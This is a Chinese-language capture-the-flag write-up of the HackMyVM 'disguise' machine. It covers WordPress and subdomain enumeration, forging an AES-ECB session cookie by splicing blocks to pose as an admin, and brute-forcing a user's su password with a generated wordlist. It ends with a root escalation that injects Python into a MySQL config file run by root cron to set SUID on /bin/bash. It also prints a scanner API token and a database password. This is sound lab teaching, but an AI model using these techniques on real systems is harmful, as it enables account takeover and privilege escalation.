---
date: 2025-05-04T12:36:22+08:00
title : 'HackMyVM-disguise'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
[0:35:57] dingtom@192.168.31.187:~ $ nmap -p- 192.168.31.105 --min-rate 5000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-04 00:36 EDT
Nmap scan report for disguise (192.168.31.105)
Host is up (0.00065s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:43:45:0E (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 2.05 seconds

[0:36:10] dingtom@192.168.31.187:~ $ feroxbuster -u 'http://192.168.31.105/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt,zip

400      GET        1l        1w        1c http://192.168.31.105/wp-admin/admin-ajax.php
302      GET        0l        0w        0c http://192.168.31.105/wp-admin/ => http://disguise.hmv/wp-login.php?redirect_to=http%3A%2F%2F192.168.31.105%2Fwp-admin%2F&reauth=1
[>-------------------] - 2s        12/2205465 3d      found:2       errors:0
🚨 Caught ctrl+c 🚨 saving scan state to ferox-http_192_168_31_105_-1746333424.state ...
[>-------------------] - 2s        12/2205465 3d      found:2       errors:0
[--------------------] - 0s         0/1102725 -       http://192.168.31.105/wp-admin/admin-ajax.php
```

扫了一下发现跳转，加个 hosts

```text
[0:41:19] dingtom@192.168.31.187:~ $ feroxbuster -u 'http://disguise.hmv/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt,zip

400      GET        1l        1w        1c http://disguise.hmv/wp-admin/admin-ajax.php
302      GET        0l        0w        0c http://disguise.hmv/wp-admin/ => http://disguise.hmv/wp-login.php?redirect_to=http%3A%2F%2Fdisguise.hmv%2Fwp-admin%2F&reauth=1
403      GET        9l       28w      277c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET      660l     3914w    62259c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        0l        0w        0c http://disguise.hmv/rss => http://disguise.hmv/feed/
301      GET        0l        0w        0c http://disguise.hmv/index.php => http://disguise.hmv/
...
500      GET        0l        0w        0c http://disguise.hmv/wp-includes/blocks/rss.php
500      GET        0l        0w        0c http://disguise.hmv/wp-includes/blocks/search.php
301      GET        0l        0w        0c http://disguise.hmv/sample-page/index.php => http://disguise.hmv/sample-page/
301      GET        9l       28w      334c http://disguise.hmv/wp-includes/blocks/archives => http://disguise.hmv/wp-includes/blocks/archives/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/02 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/13 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/category/uncategorized/0 => http://disguise.hmv/category/uncategorized/0/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/4 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/21 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/20 => http://disguise.hmv/sample-page/
200      GET        1l       14w      765c http://disguise.hmv/wp-includes/blocks/html/editor.min.css
200      GET        1l       14w      766c http://disguise.hmv/wp-includes/blocks/html/editor-rtl.min.css
200      GET       30l       55w      857c http://disguise.hmv/wp-includes/blocks/html/editor-rtl.css
200      GET       25l       56w      526c http://disguise.hmv/wp-includes/blocks/html/block.json
301      GET        0l        0w        0c http://disguise.hmv/sample-page/22 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/6 => http://disguise.hmv/sample-page/
301      GET        9l       28w      330c http://disguise.hmv/wp-includes/blocks/html => http://disguise.hmv/wp-includes/blocks/html/
301      GET        0l        0w        0c http://disguise.hmv/category/uncategorized/feed => http://disguise.hmv/category/uncategorized/feed/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/19 => http://disguise.hmv/sample-page/
404      GET        0l        0w        0c http://disguise.hmv/wp-content/22
404      GET        0l        0w        0c http://disguise.hmv/category/uncategorized/21
404      GET        0l        0w        0c http://disguise.hmv/wp-admin/5
404      GET        0l        0w        0c http://disguise.hmv/category/uncategorized/24
404      GET        0l        0w        0c http://disguise.hmv/author/simpleadmin/2004
404      GET        0l        0w        0c http://disguise.hmv/wp-admin/22
404      GET        0l        0w        0c http://disguise.hmv/wp-content/themes/17
404      GET        0l        0w        0c http://disguise.hmv/category/uncategorized/terms
302      GET        0l        0w        0c http://disguise.hmv/admin => http://disguise.hmv/wp-admin/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/26 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/0 => http://disguise.hmv/sample-page/0/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/7 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/17 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/27 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/29 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/25 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/feed => http://disguise.hmv/sample-page/feed/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/28 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/23 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/2007 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/30 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/sample-page/9 => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/comments/feed/rss => http://disguise.hmv/comments/feed/
200      GET        1l        6w      176c http://disguise.hmv/wp-includes/blocks/video/theme-rtl.min.css
200      GET      102l      197w     1964c http://disguise.hmv/wp-includes/blocks/video/block.json
404      GET        0l        0w        0c http://disguise.hmv/wp-content/legal
404      GET        0l        0w        0c http://disguise.hmv/wp-content/28
404      GET        0l        0w        0c http://disguise.hmv/wp-content/linux
404      GET        0l        0w        0c http://disguise.hmv/wp-content/9
404      GET        0l        0w        0c http://disguise.hmv/wp-content/forums
404      GET        0l        0w        0c http://disguise.hmv/wp-content/banners
301      GET        0l        0w        0c http://disguise.hmv/wp-includes/IXR/atom => http://disguise.hmv/wp-includes/IXR/feed/atom/
301      GET        0l        0w        0c http://disguise.hmv/wp-includes/IXR/s => http://disguise.hmv/sample-page/
301      GET        0l        0w        0c http://disguise.hmv/2025/04/01 => http://disguise.hmv/2025/04/01/
301      GET        9l       28w      331c http://disguise.hmv/wp-includes/blocks/video => http://disguise.hmv/wp-includes/blocks/video/
404      GET        0l        0w        0c http://disguise.hmv/0/downloads
404      GET        0l        0w        0c http://disguise.hmv/0/02
301      GET        0l        0w        0c http://disguise.hmv/0/feed => http://disguise.hmv/0/feed/
301      GET        9l       28w      333c http://disguise.hmv/wp-includes/blocks/buttons => http://disguise.hmv/wp-includes/blocks/buttons/
301      GET        0l        0w        0c http://disguise.hmv/feed/feed => http://disguise.hmv/feed/
301      GET        0l        0w        0c http://disguise.hmv/comments/feed/feed => http://disguise.hmv/comments/feed/
200      GET      689l     4165w    67935c http://disguise.hmv/2025/04/
```

特别多的目录，这里我省略掉了。

```text
[0:45:09] dingtom@192.168.31.187:~ $ wfuzz --hw 4602 -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://disguise.hmv/ -H "Host:FUZZ.disguise.hmv"
 /usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz's documentation for more information.
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://disguise.hmv/
Total requests: 19966

=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000001:   301        0 L      0 W        0 Ch        "www"
000005051:   200        18 L     52 W       846 Ch      "dark"
000009532:   400        10 L     35 W       301 Ch      "#www"
000010581:   400        10 L     35 W       301 Ch      "#mail"


[1:04:01] dingtom@192.168.31.187:~ $ wpscan --url http://disguise.hmv/ -e cb,dbe,u,ap --api-token a5ZYRe6esIidxKMZFUDNvanXw7eH5tUobDr8jjFMmoU --random-user-agent --plugins-detection aggressive
[i] It seems like you have not updated the database for some time.
[?] Do you want to update now? [Y]es [N]o, default: [N]Y
[i] Updating the Database ...
[i] Update completed.

[+] URL: http://disguise.hmv/ [192.168.31.105]
[+] Started: Sun May  4 01:04:21 2025

Interesting Finding(s):

[+] Headers
 | Interesting Entry: Server: Apache/2.4.59 (Debian)
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] robots.txt found: http://disguise.hmv/robots.txt
 | Interesting Entries:
 |  - /wp-admin/
 |  - /wp-admin/admin-ajax.php
 | Found By: Robots Txt (Aggressive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://disguise.hmv/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://disguise.hmv/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] Upload directory has listing enabled: http://disguise.hmv/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://disguise.hmv/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 6.8.1 identified (Latest, released on 2025-04-30).
 | Found By: Rss Generator (Passive Detection)
 |  - http://disguise.hmv/feed/, <generator>https://wordpress.org/?v=6.8.1</generator>
 |  - http://disguise.hmv/comments/feed/, <generator>https://wordpress.org/?v=6.8.1</generator>

[+] WordPress theme in use: newscrunch
 | Location: http://disguise.hmv/wp-content/themes/newscrunch/
 | Last Updated: 2025-04-29T00:00:00.000Z
 | Readme: http://disguise.hmv/wp-content/themes/newscrunch/readme.txt
 | [!] The version is out of date, the latest version is 1.8.4.6
 | Style URL: http://disguise.hmv/wp-content/themes/newscrunch/style.css?ver=6.8.1
 | Style Name: Newscrunch
 | Style URI: https://spicethemes.com/newscrunch
 | Description: Newscrunch is a magazine and blog theme. It is a lightweight, elegant, and fully responsive theme sp...
 | Author: spicethemes
 | Author URI: https://spicethemes.com
 |
 | Found By: Css Style In Homepage (Passive Detection)
 | Confirmed By: Css Style In 404 Page (Passive Detection)
 |
 | Version: 1.8.4.2 (80% confidence)
 | Found By: Style (Passive Detection)
 |  - http://disguise.hmv/wp-content/themes/newscrunch/style.css?ver=6.8.1, Match: 'Version: 1.8.4.2'

[+] Enumerating All Plugins (via Aggressive Methods)
Checking Known Locations - Time: 00:12:30 <========================================================================> (110337 / 110337) 100.00% Time: 00:12:30
[+] Checking Plugin Versions (via Passive and Aggressive Methods)

[i] Plugin(s) Identified:

[+] akismet
 | Location: http://disguise.hmv/wp-content/plugins/akismet/
 | Latest Version: 5.3.7
 | Last Updated: 2025-04-14T23:37:00.000Z
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://disguise.hmv/wp-content/plugins/akismet/, status: 403
 |
 | [!] 1 vulnerability identified:
 |
 | [!] Title: Akismet 2.5.0-3.1.4 - Unauthenticated Stored Cross-Site Scripting (XSS)
 |     Fixed in: 3.1.5
 |     References:
 |      - https://wpscan.com/vulnerability/1a2f3094-5970-4251-9ed0-ec595a0cd26c
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2015-9357
 |      - http://blog.akismet.com/2015/10/13/akismet-3-1-5-wordpress/
 |      - https://blog.sucuri.net/2015/10/security-advisory-stored-xss-in-akismet-wordpress-plugin.html
 |
 | The version could not be determined.

[+] feed
 | Location: http://disguise.hmv/wp-content/plugins/feed/
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://disguise.hmv/wp-content/plugins/feed/, status: 200
 |
 | The version could not be determined.

[+] Enumerating Config Backups (via Passive and Aggressive Methods)
 Checking Config Backups - Time: 00:00:00 <===============================================================================> (137 / 137) 100.00% Time: 00:00:00
[i] No Config Backups Found.

[+] Enumerating DB Exports (via Passive and Aggressive Methods)
 Checking DB Exports - Time: 00:00:00 <=====================================================================================> (75 / 75) 100.00% Time: 00:00:00
[i] No DB Exports Found.

[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00 <================================================================================> (10 / 10) 100.00% Time: 00:00:00
[i] User(s) Identified:

[+] simpleadmin
 | Found By: Author Posts - Author Pattern (Passive Detection)
 | Confirmed By:
 |  Wp Json Api (Aggressive Detection)
 |   - http://disguise.hmv/wp-json/wp/v2/users/?per_page=100&page=1
 |  Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 |  Login Error Messages (Aggressive Detection)

[+] simpleAdmin
 | Found By: Rss Generator (Passive Detection)
 | Confirmed By:
 |  Rss Generator (Aggressive Detection)
 |  Login Error Messages (Aggressive Detection)

[+] WPScan DB API OK
 | Plan: free
 | Requests Done (during the scan): 4
 | Requests Remaining: 21

[+] Finished: Sun May  4 01:17:06 2025
[+] Requests Done: 110629
[+] Cached Requests: 13
[+] Data Sent: 30.543 MB
[+] Data Received: 47.202 MB
[+] Memory used: 470.93 MB
[+] Elapsed time: 00:12:44
```

打开 http://dark.disguise.hmv/ 主页是个商店的

（这个洛丽塔的裙子真不错）

先注册一个 a:a 进去看一下

顺便把所有的包都交给 sqlmap 跑一下，因为这是 hard

这个地方前端有字数验证，我们请求验证码之后直接改包注册

存在这个用户

然后我卡死在这了，感谢群友 qiaojojo 的wp，这里是一个对 dark_session 的伪造

我们多注册一点用户观察一下规律

首先我们得知，这里的 dark_session 是不变的，应该是一个加密的凭证，而且不是非对称的加密

```text
a
bxgIMpx0LFnwYPwx7tl37A==
aaaaaaa
ewr9REpq35yt/CEAXFveiQ==
aaaaaaaa
5SKl5Bbstz3e0GrQ8QBCkA==
aaaaaaaaaa
Hxs4O2FVu/QM9EqHsnvrOA==
aaaaaaaaaaa
OuQ8RKZ9v61RFPShspbyzg==
aaaaaaaaaaaa
FUoxH12UY/N58pkbRNAAf8JwkfrsOdSxW16pbszGJLY=
```

可以看到 12 个 a 就翻倍了

继续探索

```text
bbbbbbbbbbbb
bTNkZa3bH9/+krAEJafpfcJwkfrsOdSxW16pbszGJLY=
```

可以看到后面是一样的

根据每 16 字节分段的性质，正常来说应该输⼊字符串⻓度为 16 时才会进⾏分段，推断这⾥可能 是有⼀个⻓度为 4 字节 的什么东⻄ 进⾏了拼

接、插⼊，或者是对输⼊做了什么运算。

这种性质⽐较符合 ECB（电⼦密本⽅式） 的⼯作模式，并且这种加密的缺陷就是同⼀个数据块，明⽂和密⽂是可以⼀⼀对应的。

可以根据前面很多a的密文可以得知，如果在前面后面就会有一定的重复，所以我们考虑在前面

根据这种算法补位逻辑，不满 16 位的会按照

```text
12345678901234\0x2\0x2
1234567890123\0x3\0x3\0x3
```

这样的逻辑，我们尝试伪造

```text
simpleAdmin\0x01
```

先生成 0x01 的值

组合起来

```text
+1+3/NxCLcIR0Jq9qDudF8JwkfrsOdSxW16pbszGJLY=
```

我们拿到这个session

只取第一部分

改一下值

最后的值

```text
%2b%31%2b%33%2f%4e%78%43%4c%63%49%52%30%4a%71%39%71%44%75%64%46%77%3d%3d
```

管理后台能直接传 php，但是我们不知道文件位置

有个 sql 注入

```text
(remote) www-data@disguise:/var/www/dark/images$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data

(remote) www-data@disguise:/var/www/dark$ cat config.php
<?php

$DB_USER = 'dark_db_admin';
$DB_PASS = 'Str0ngPassw0d1***';
$DB_NAME = 'dark_shop';

?>

(remote) www-data@disguise:/var/www/dark$ grep sh /etc/passwd
root:x:0:0:root:/root:/bin/bash
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
darksoul:x:1000:1000:,,,:/home/darksoul:/bin/bash

$ cat d.py
import itertools

base = "Str0ngPassw0d1"
chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*?"

with open("dict.txt", "w") as f:
    for combo in itertools.product(chars, repeat=3):
        f.write(base + ''.join(combo) + "\n")

(remote) www-data@disguise:/tmp$ ./suForce -u darksoul -p dict.txt
Str0ngPassw0d1???

(remote) darksoul@disguise:/home/darksoul$ cat user.txt
Good good study & Day day up,but where is the flag?

(remote) darksoul@disguise:/home/darksoul$ cat user.txt -A
Good good study & Day day up,but where is the flag?$
hmv{hiddenflag}^M

2025/05/16 05:01:04 CMD: UID=0     PID=1      | /sbin/init splash
2025/05/16 05:02:01 CMD: UID=0     PID=18918  | /usr/sbin/CRON -f
2025/05/16 05:02:01 CMD: UID=0     PID=18919  | /usr/sbin/CRON -f
2025/05/16 05:02:01 CMD: UID=0     PID=18920  | /bin/sh -c /usr/bin/python3 /opt/query.py /home/darksoul/config.ini > /home/darksoul/darkshopcount
2025/05/16 05:02:01 CMD: UID=0     PID=18921  | /usr/bin/python3 /opt/query.py /home/darksoul/config.ini
2025/05/16 05:02:01 CMD: UID=0     PID=18922  | /bin/sh -c uname -p 2> /dev/null
2025/05/16 05:03:01 CMD: UID=0     PID=18923  | /usr/sbin/CRON -f
2025/05/16 05:03:01 CMD: UID=0     PID=18924  | /usr/sbin/CRON -f
2025/05/16 05:03:01 CMD: UID=0     PID=18925  | /bin/sh -c /usr/bin/python3 /opt/query.py /home/darksoul/config.ini > /home/darksoul/darkshopcount
2025/05/16 05:03:02 CMD: UID=0     PID=18926  | /usr/bin/python3 /opt/query.py /home/darksoul/config.ini
2025/05/16 05:03:02 CMD: UID=0     PID=18927  | /bin/sh -c uname -p 2> /dev/null

(remote) darksoul@disguise:/home/darksoul$ cat /opt/query.py
import mysql.connector
import sys

def main():
    if len(sys.argv) != 2:
        print("Usage: python query.py <configfile>")
        sys.exit(1)

    cnf = sys.argv[1]

    try:
        conn = mysql.connector.connect(read_default_file=cnf)
        cursor = conn.cursor()

        query = 'SELECT COUNT(*) FROM users'
        cursor.execute(query)
        results = cursor.fetchall()
        print(f"users count:{results[0][0]}")

        query = 'SELECT COUNT(*) FROM products'
        cursor.execute(query)
        results = cursor.fetchall()
        print(f"products count:{results[0][0]}")
    except mysql.connector.Error as err:
        print(f"db connect error: {err}")
    finally:
        if 'cursor' in locals():
            cursor.close()
        if 'conn' in locals() and conn.is_connected():
            conn.close()

if __name__ == "__main__":
    main()


(remote) darksoul@disguise:/home/darksoul$ cat config.ini > config.ini.bak
(remote) darksoul@disguise:/home/darksoul$ nano config.ini.bak
...
allow_local_infile=__import__('os').system('chmod +s /bin/bash')
(remote) darksoul@disguise:/home/darksoul$ rm -f config.ini && mv config.ini.bak config.ini

(remote) darksoul@disguise:/home/darksoul$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1168776 Apr 18  2019 /bin/bash

(remote) darksoul@disguise:/home/darksoul$ bash -p
(remote) root@disguise:/root# id
uid=1000(darksoul) gid=1000(darksoul) euid=0(root) egid=0(root) groups=0(root),1000(darksoul)
(remote) root@disguise:/root# cat root.txt
#Congratulations!!!
hmv{CVE-2025-21548}
```
